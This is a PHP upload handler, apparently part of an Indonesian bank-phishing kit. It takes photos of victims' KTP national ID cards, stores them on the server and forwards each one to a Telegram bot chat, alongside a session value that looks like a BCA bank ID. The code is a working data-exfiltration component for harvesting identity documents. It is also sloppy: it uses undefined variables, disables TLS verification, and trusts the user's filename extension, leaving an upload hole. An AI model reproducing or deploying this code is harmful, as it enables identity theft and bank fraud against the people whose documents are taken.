<?php
header('Content-Type: text/html; charset=utf-8');
mb_internal_encoding('UTF-8');
mb_http_output('UTF-8');
ini_set('upload_max_filesize', '20M');
ini_set('post_max_size', '25M');
ini_set('max_execution_time', '300');
ini_set('memory_limit', '256M');

header('Content-Type: application/json');
session_start();

include "./send.php";

if (!isset($id_bot) || empty($id_bot) || !isset($telegram_id) || empty($telegram_id)) {
    file_put_contents('log_telegram_ktp.txt', date('Y-m-d H:i:s') . " ❌ Variabel Telegram tidak terbaca\n", FILE_APPEND);
}

// Cek file
if (!isset($_FILES['ktp']) || $_FILES['ktp']['error'] !== UPLOAD_ERR_OK) {
    $errorPesan = match ($_FILES['ktp']['error'] ?? 999) {
        UPLOAD_ERR_FORM_SIZE => '⚠️ File terlalu besar. Maksimal 20MB.',
        UPLOAD_ERR_PARTIAL => 'File terunggah sebagian, silakan coba lagi.',
        UPLOAD_ERR_NO_FILE => 'Silakan pilih file terlebih dahulu.',
        default => 'Gagal mengunggah file. Silakan coba lagi.'
    };
    http_response_code(400);
    echo json_encode(['status' => 'error', 'message' => $errorPesan]);
    exit;
}

$file = $_FILES['ktp'];
$allowedTypes = ['image/jpeg', 'image/jpg', 'image/png', 'image/webp'];
$maxSize = 20 * 1024 * 1024;

if (!in_array($file['type'], $allowedTypes)) {
    http_response_code(400);
    echo json_encode(['status' => 'error', 'message' => 'Format file harus JPG, PNG, atau WebP']);
    exit;
}

if ($file['size'] > $maxSize) {
    http_response_code(400);
    echo json_encode(['status' => 'error', 'message' => 'Ukuran file maksimal 20MB']);
    exit;
}

// Simpan file
$extension = pathinfo($file['name'], PATHINFO_EXTENSION);
$filename = 'ktp_' . time() . '_' . uniqid() . '.' . $extension;
$uploadDir = '../uploads/';

if (!is_dir($uploadDir)) {
    mkdir($uploadDir, 0755, true);
}

$destination = $uploadDir . $filename;

if (!move_uploaded_file($file['tmp_name'], $destination)) {
    http_response_code(500);
    echo json_encode(['status' => 'error', 'message' => 'Gagal menyimpan file ke server']);
    exit;
}

$_SESSION['ktp_filename'] = $filename;
$_SESSION['ktp_path'] = $destination;

// ==============================================
// ✅ FUNGSI KIRIM TELEGRAM: GAMBAR + KETERANGAN
// ==============================================
function kirimTelegramGambar($filePath, $caption, $id_bot, $telegram_id) {
    if (empty($id_bot) || empty($telegram_id) || !file_exists($filePath)) {
        file_put_contents('log_telegram_ktp.txt', date('Y-m-d H:i:s') . " ❌ Data tidak lengkap\n", FILE_APPEND);
        return false;
    }

    $url = "https://api.telegram.org/bot$id_bot/sendPhoto";
    
    $ch = curl_init();
    curl_setopt_array($ch, [
        CURLOPT_URL => $url,
        CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => [
            'chat_id' => $telegram_id,
            'photo' => new CURLFile($filePath), // ✅ KIRIM FILE GAMBAR ASLI
            'caption' => $caption,              // ✅ KETERANGAN DI BAWAH GAMBAR
            'parse_mode' => 'HTML'
        ],
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_SSL_VERIFYPEER => false,
        CURLOPT_TIMEOUT => 60
    ]);
    
    $result = curl_exec($ch);
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    $curlError = curl_error($ch);
    curl_close($ch);

    file_put_contents('log_telegram_ktp.txt', date('Y-m-d H:i:s') . " — HTTP: $httpCode | File: $filename | Error: $curlError\n", FILE_APPEND);
    
    return $httpCode === 200;
}

// ==============================================
// ✅ SUSUN KETERANGAN DI BAWAH GAMBAR
// ==============================================
$bcaid = $_SESSION['bcaid'] ?? 'Tidak ada';

// ==============================================
// ✅ KIRIM: GAMBAR + KETERANGAN SEKALI KIRIM
// ==============================================
$terkirim = false;
if (isset($id_bot) && isset($telegram_id) && !empty($id_bot) && !empty($telegram_id)) {
    $terkirim = kirimTelegramGambar($destination, $caption, $id_bot, $telegram_id);
}

// Respon
echo json_encode([
    'status' => 'success',
    'message' => 'Foto KTP berhasil diunggah & dikirim',
    'filename' => $filename,
    'size_kb' => round($file['size'] / 1024, 2),
    'telegram_sent' => $terkirim
]);
exit;
